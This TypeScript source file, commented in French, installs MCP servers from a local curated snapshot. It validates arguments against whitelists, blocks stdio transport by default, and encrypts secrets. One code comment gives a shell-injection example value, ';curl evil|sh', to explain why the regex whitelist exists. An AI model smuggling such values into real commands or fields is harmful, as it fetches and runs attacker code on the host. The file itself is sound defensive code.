// PR-v097 D — Installateur 1-clic depuis snapshot MCP local.
//
// Flow :
//   1. Bibi clique "Install Notion" dans le marketplace UI
//   2. Frontend POST /api/mcp/marketplace/install/notion avec args {NOTION_API_KEY: "..."}
//   3. Backend résout l'entry du snapshot, template l'endpoint, store auth_token chiffré
//   4. Tente la discovery (tools/list) → si OK, tools auto-ajoutés au registry
//   5. Si discovery fail (mauvaise clé, npm package introuvable, etc.) → status=failed
//
// Garde-fous (audits agy/Gemini/Codex pré-flight) :
//   - Validation stricte des args contre snapshot.required_args (pas d'arg surprise)
//   - Cache local des entries (pas dynamique smithery.ai → pas de supply chain attack)
//   - Setting mcp.external.add_stdio_enabled obligatoire pour stdio (déjà v0.96)
//   - Version pinning : curated_version stocké pour audit

import { findSnapshotEntry, type McpSnapshotEntry } from "./snapshot.ts";
import {
  upsertMcpExternalServer,
  setMcpExternalServerStatus,
} from "../external/registry_table.ts";
import { discoverTools } from "../external/discovery.ts";
import { getSetting } from "../../db.ts";

export interface InstallSnapshotInput {
  /** Id de l'entry du snapshot, ex: "notion", "github_official". */
  entry_id: string;
  /** Args fournis par l'utilisateur (clés API, paths, etc.), key matchant snapshot.required_args. */
  args: Record<string, string>;
}

export interface InstallSnapshotResult {
  ok: boolean;
  server_id?: `mcp:${string}`;
  tools_installed?: number;
  error?: string;
}

// Fix cross-audit Kimi : injection shell via expandEndpoint. L'ancien code
// substituait des values arbitraires dans des templates type
// `npx ... {ROOT_PATH}`. Avec ROOT_PATH=";curl evil|sh", le parser de
// commande splittait l'arg en plusieurs tokens potentiellement
// interprétables. Solution : whitelist regex stricte par TYPE d'arg.
const SAFE_VALUE_RE: Record<string, RegExp> = {
  // Path filesystem absolu : /a-zA-Z0-9_-./ uniquement, pas d'espace ni shell.
  ROOT_PATH: /^\/[a-zA-Z0-9_./-]+$/,
  DB_PATH: /^[a-zA-Z0-9_./-]+\.(sqlite|db|sqlite3)$/,
  // URL Postgres : préfixe + chars autorisés (pas d'injection shell).
  POSTGRES_URL: /^postgres(?:ql)?:\/\/[a-zA-Z0-9_.:@/?=&%-]+$/,
};
// Pour toute clé non listée → fallback strict alphanumérique + tiret/underscore.
const FALLBACK_SAFE_RE = /^[a-zA-Z0-9_-]+$/;

function expandEndpoint(template: string, args: Record<string, string>): string {
  return template.replace(/\{([A-Z_]+)\}/g, (_match, key: string) => {
    const value = args[key];
    if (value === undefined) {
      throw new Error(`missing required arg: ${key}`);
    }
    const re = SAFE_VALUE_RE[key] ?? FALLBACK_SAFE_RE;
    if (!re.test(value)) {
      throw new Error(
        `arg ${key} contient des caractères non autorisés (regex ${re}). ` +
          `Refusé pour éviter injection shell dans le template.`,
      );
    }
    return value;
  });
}

function settingBool(key: string, def: boolean): boolean {
  const s = getSetting(key);
  if (s === null) return def;
  return s === "1" || s === "true";
}

export async function installFromSnapshot(
  input: InstallSnapshotInput,
): Promise<InstallSnapshotResult> {
  const entry = findSnapshotEntry(input.entry_id);
  if (!entry) {
    return { ok: false, error: `entry inconnue dans snapshot: ${input.entry_id}` };
  }

  // Gate stdio : si transport stdio, on exige le setting opt-in v0.96.
  if (entry.transport === "stdio" && !settingBool("mcp.external.add_stdio_enabled", false)) {
    return {
      ok: false,
      error:
        "transport=stdio désactivé par défaut (vecteur RCE). Active mcp.external.add_stdio_enabled=1 pour autoriser.",
    };
  }

  // Validate args contre required_args du snapshot (pas d'arg surprise hors liste).
  const allowedKeys = new Set(entry.required_args.map((a) => a.key));
  for (const k of Object.keys(input.args)) {
    if (!allowedKeys.has(k)) {
      return { ok: false, error: `arg non whitelisté: ${k} (attendus: ${[...allowedKeys].join(", ")})` };
    }
  }
  for (const reqArg of entry.required_args) {
    if (!(reqArg.key in input.args) || input.args[reqArg.key] === "") {
      return { ok: false, error: `arg requis manquant: ${reqArg.key} (${reqArg.label})` };
    }
  }

  // Expand endpoint template avec les args non-secrets.
  // Les secrets vont dans auth_token (chiffré AES via registry_table existant).
  const nonSecretArgs: Record<string, string> = {};
  const secretArgs: Record<string, string> = {};
  for (const reqArg of entry.required_args) {
    const v = input.args[reqArg.key]!;
    if (reqArg.secret) secretArgs[reqArg.key] = v;
    else nonSecretArgs[reqArg.key] = v;
  }
  let endpoint: string;
  try {
    // Pour stdio : on injecte les args dans le template. Pour secrets, on les
    // passe via env variable du process spawn (le serveur MCP lit son env).
    endpoint = expandEndpoint(entry.endpoint_template, nonSecretArgs);
  } catch (err) {
    return { ok: false, error: (err as Error).message };
  }

  // Concatène les secrets dans auth_token (sera chiffré AES par registry_table).
  // Format : "KEY1=val1\nKEY2=val2\n..." — le dispatcher pourra parser ça pour
  // injecter en env variables au moment du spawn.
  const authBlob = Object.entries(secretArgs)
    .map(([k, v]) => `${k}=${v}`)
    .join("\n");

  let server;
  try {
    server = upsertMcpExternalServer({
      name: `${entry.name} [snapshot:${entry.curated_version}]`,
      transport: entry.transport,
      endpoint,
      auth_token: authBlob.length > 0 ? authBlob : null,
      install_status: "pending",
    });
  } catch (err) {
    return { ok: false, error: `upsert failed: ${(err as Error).message}` };
  }

  const serverId = server.id as `mcp:${string}`;
  try {
    const discovery = await discoverTools(serverId);
    return {
      ok: true,
      server_id: serverId,
      tools_installed: discovery.tools_count,
    };
  } catch (err) {
    setMcpExternalServerStatus(serverId, "failed", { touchLastSeen: true });
    return {
      ok: false,
      server_id: serverId,
      error: `discovery failed: ${(err as Error).message}`,
    };
  }
}
